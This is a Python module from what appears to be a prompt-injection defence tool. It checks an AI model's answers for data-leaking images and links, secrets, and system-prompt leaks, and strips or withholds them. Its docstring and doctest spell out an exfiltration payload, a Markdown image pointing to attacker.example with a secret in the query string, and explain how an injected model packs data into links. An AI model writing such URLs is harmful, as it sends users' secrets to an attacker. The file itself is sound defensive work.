"""Output guard: stop the model's answer from leaking data on its way out.

Four checks on the assistant's text:

* **Images** (Markdown ``![..](url)``, reference definitions ``[id]: url``
  and HTML ``<img src>``) whose host is not allowed. A client that renders
  Markdown loads the image without a click, so an attacker who gets the
  model to write ``![x](https://attacker.example/p.png?d=<secret>)`` receives
  the secret. ``unlisted_image`` removes the image.
* **Links** (Markdown ``[text](url)`` and bare URLs) to a host that is not
  allowed. Which of them are removed depends on the registry's
  ``output.links`` scope (:class:`~shield.core.tool_registry.LinkScope`). The
  default, ``grounded``, keeps a link the model quotes verbatim from the
  conversation's untrusted content (citing a source, returning a link the
  user asked for) and removes one it built, decoded or invented, which is how
  an injected model writes an attacker's link or packs data into one.
  ``data`` removes only links that carry a query string or fragment;
  ``allowlist`` removes every link to an unlisted domain. ``unlisted_link``
  keeps the link text and drops the URL.
* **Sensitive data**: credentials and payment card, IBAN and US social
  security numbers. ``sensitive_data`` redacts them.
* **System prompt leak**: the answer repeats :data:`LEAK_MIN_SHINGLES` or
  more five-word runs of the system prompt (or all of a short one).
  ``prompt_leak`` withholds the answer.

A host is allowed if it is in the registry's ``output.allowed_domains`` (or
a subdomain of one) or, except in the ``allowlist`` scope, appears in a
trusted message, so a URL the user pasted still works. The policy's
``output`` rules give each finding its action; the guard returns the text
with every ``sanitize`` edit applied. ADR 0017 and ADR 0019 record the
design.

Example:
    >>> from shield.core.policy import OutputRules
    >>> guard = OutputGuard(OutputRules())
    >>> result = guard.inspect("![s](https://attacker.example/p.png?d=1) Done.", OutputContext())
    >>> result.text
    '[image removed by InjectionShield] Done.'
"""

from __future__ import annotations

import json
import re
from dataclasses import dataclass, field
from urllib.parse import urlsplit

from shield.core.aggregator import Finding
from shield.core.policy import OutputRules
from shield.core.tool_registry import LinkScope, domain_allowed
from shield.core.types import Action, Label, Layer, Verdict
from shield.layers.sensitive import IDENTIFIER_KINDS, find_personal_data, find_secrets
from shield.layers.taint import Entity, EntityKind, TaintSet, shingles, url_host

LEAK_MIN_SHINGLES = 8
"""Five-word runs of the system prompt an answer may not repeat (about twelve
words verbatim)."""

LEAK_MIN_PROMPT_SHINGLES = 3
"""System prompts shorter than this many five-word runs (seven words) are
too generic to tell a leak from a coincidence, and are not checked."""

MAX_GUARD_CHARS = 200_000
"""Longest answer inspected; longer answers are withheld by the proxy's
response size limit before they get here."""

IMAGE_REMOVED = "[image removed by InjectionShield]"
LINK_REMOVED = "[link removed by InjectionShield]"

_URL = r"(?P<url>[^\s)<>\"']{1,2048})"
_MD_IMAGE = re.compile(
    r"!\[(?P<text>[^\]\n]{0,500})\]\(\s*<?" + _URL + r">?(?:\s+\"[^\"\n]{0,200}\")?\s*\)"
)
_MD_LINK = re.compile(
    r"(?<!!)\[(?P<text>[^\]\n]{0,500})\]\(\s*<?" + _URL + r">?(?:\s+\"[^\"\n]{0,200}\")?\s*\)"
)
_REF_DEF = re.compile(
    r"^[ ]{0,3}\[(?P<text>[^\]\n]{1,200})\]:[ \t]*<?" + _URL + r">?.*$", re.MULTILINE
)
_HTML_IMG = re.compile(
    r"<img\b[^>]{0,1000}?\bsrc\s*=\s*[\"']?" + _URL + r"[^>]{0,1000}>", re.IGNORECASE
)
_BARE_URL = re.compile(r"\bhttps?://[^\s<>\"'`)\]]{1,2048}", re.IGNORECASE)


@dataclass(frozen=True, slots=True)
class OutputContext:
    """What the guard knows about the conversation.

    Attributes:
        allowed_domains: Domains from the registry's ``output`` section.
        trusted_domains: Domains named in trusted messages.
        system_prompt: The trusted system messages, joined.
        links: Which links to unlisted domains pass.
        taint: Fingerprints of the conversation's untrusted content, used to
            tell a quoted link from a built one.
    """

    allowed_domains: tuple[str, ...] = ()
    trusted_domains: frozenset[str] = frozenset()
    system_prompt: str = ""
    links: LinkScope = LinkScope.GROUNDED
    taint: TaintSet = field(default_factory=TaintSet, compare=False)

    def allows(self, url: str) -> bool:
        """Whether ``url`` may appear without further checks.

        True for a relative URL, an allowlisted host and, outside the
        ``allowlist`` scope, a host named in a trusted message.
        """
        host = url_host(url)
        if host is None:
            try:
                return not urlsplit(url).scheme
            except ValueError:
                return False
        if domain_allowed(host, self.allowed_domains):
            return True
        return self.links is not LinkScope.ALLOWLIST and host in self.trusted_domains

    def quoted(self, url: str) -> bool:
        """Whether ``url`` appears verbatim in the untrusted content."""
        return self.taint.source_of(Entity(EntityKind.URL, url.lower())) is not None

    def link_problem(self, url: str) -> str | None:
        """Why a link to ``url`` must go, or ``None`` if it may stay."""
        if self.allows(url):
            return None
        if self.links is LinkScope.ALLOWLIST:
            return "is not on the output allowlist"
        if self.links is LinkScope.DATA:
            return "carries a query string or fragment" if _carries_data(url) else None
        if self.quoted(url):
            return None
        return "was not named by the user or quoted from the conversation"


@dataclass(frozen=True, slots=True)
class GuardResult:
    """What the guard found and the answer with ``sanitize`` edits applied.

    Attributes:
        text: The answer after every finding whose action is ``sanitize``.
        findings: Every finding, in the order the checks ran.
    """

    text: str
    findings: tuple[Finding, ...]


@dataclass(frozen=True, slots=True)
class _Link:
    start: int
    end: int
    url: str
    replacement: str


@dataclass
class _Edits:
    findings: list[Finding] = field(default_factory=list)
    spans: list[tuple[int, int, str]] = field(default_factory=list)
    covered: list[tuple[int, int]] = field(default_factory=list)

    def add(self, finding: Finding, span: tuple[int, int, str]) -> None:
        self.findings.append(finding)
        # Text already judged (for example an image whose rule is ``allow``)
        # is not judged again as a bare link.
        self.covered.append(span[:2])
        if finding.action is Action.SANITIZE:
            self.spans.append(span)

    def apply(self, text: str) -> str:
        out: list[str] = []
        cursor = 0
        for start, end, replacement in sorted(self.spans):
            if start < cursor:
                continue
            out += [text[cursor:start], replacement]
            cursor = end
        return "".join([*out, text[cursor:]])


def _carries_data(url: str) -> bool:
    try:
        parts = urlsplit(url)
    except ValueError:
        return True
    return bool(parts.query or parts.fragment)


class OutputGuard:
    """Inspect and sanitize model answers.

    Args:
        rules: The policy's actions for each kind of finding.
    """

    def __init__(self, rules: OutputRules) -> None:
        """Store the rules."""
        self._rules = rules

    def inspect(self, text: str, context: OutputContext) -> GuardResult:
        """Check one answer.

        Args:
            text: The assistant's text.
            context: Allowed domains and the system prompt.

        Returns:
            The findings and the sanitized text.
        """
        text = text[:MAX_GUARD_CHARS]
        edits = _Edits()
        self._images(text, context, edits)
        self._links(text, context, edits)
        cleaned = edits.apply(text)
        sensitive = self._sensitive(cleaned)
        leak = self._leak(text, context.system_prompt)
        findings = [*edits.findings, *sensitive.findings, *leak]
        return GuardResult(sensitive.apply(cleaned), tuple(findings))

    def _finding(self, label: Label, action: Action, reason: str) -> Finding:
        verdict = Verdict(score=1.0, label=label, reasons=(reason,), layer=Layer.OUTPUT_GUARD)
        return Finding(verdict, action)

    def _images(self, text: str, context: OutputContext, edits: _Edits) -> None:
        for pattern in (_MD_IMAGE, _REF_DEF, _HTML_IMG):
            for match in pattern.finditer(text):
                url = match.group("url")
                if context.allows(url):
                    continue
                host = json.dumps(url_host(url) or url[:80])
                reason = f"OUT-IMAGE image or link target from unlisted domain {host}"
                finding = self._finding(Label.EXFILTRATION, self._rules.unlisted_image, reason)
                edits.add(finding, (match.start(), match.end(), IMAGE_REMOVED))

    def _links(self, text: str, context: OutputContext, edits: _Edits) -> None:
        taken = list(edits.covered)
        for match in _MD_LINK.finditer(text):
            link = _Link(match.start(), match.end(), match.group("url"), match.group("text"))
            self._link(link, context, edits)
            taken.append((match.start(), match.end()))
        for match in _BARE_URL.finditer(text):
            if any(s <= match.start() < e for s, e in taken):
                continue
            url = match.group().rstrip(".,;:!?")
            self._link(
                _Link(match.start(), match.start() + len(url), url, LINK_REMOVED), context, edits
            )

    def _link(self, link: _Link, context: OutputContext, edits: _Edits) -> None:
        problem = context.link_problem(link.url)
        if problem is None:
            return
        host = json.dumps(url_host(link.url) or link.url[:80])
        reason = f"OUT-LINK link to unlisted domain {host} {problem}"
        finding = self._finding(Label.EXFILTRATION, self._rules.unlisted_link, reason)
        edits.add(finding, (link.start, link.end, link.replacement))

    def _sensitive(self, text: str) -> _Edits:
        edits = _Edits()
        found = find_secrets(text) + [
            f for f in find_personal_data(text) if f.kind in IDENTIFIER_KINDS
        ]
        for item in sorted(found, key=lambda f: (f.start, f.end)):
            reason = f"OUT-SENSITIVE answer contains a {item.kind} ({item.detail})"
            finding = self._finding(Label.SENSITIVE_DATA, self._rules.sensitive_data, reason)
            edits.add(finding, (item.start, item.end, f"[REDACTED:{item.kind}]"))
        return edits

    def _leak(self, text: str, system_prompt: str) -> list[Finding]:
        prompt = shingles(system_prompt)
        if len(prompt) < LEAK_MIN_PROMPT_SHINGLES:
            return []
        hits = len(shingles(text) & prompt)
        if hits < min(LEAK_MIN_SHINGLES, len(prompt)):
            return []
        reason = f"OUT-PROMPT-LEAK answer repeats {hits} five-word runs of the system prompt"
        return [self._finding(Label.SENSITIVE_DATA, self._rules.prompt_leak, reason)]


__all__ = [
    "IMAGE_REMOVED",
    "LEAK_MIN_PROMPT_SHINGLES",
    "LEAK_MIN_SHINGLES",
    "LINK_REMOVED",
    "GuardResult",
    "OutputContext",
    "OutputGuard",
]
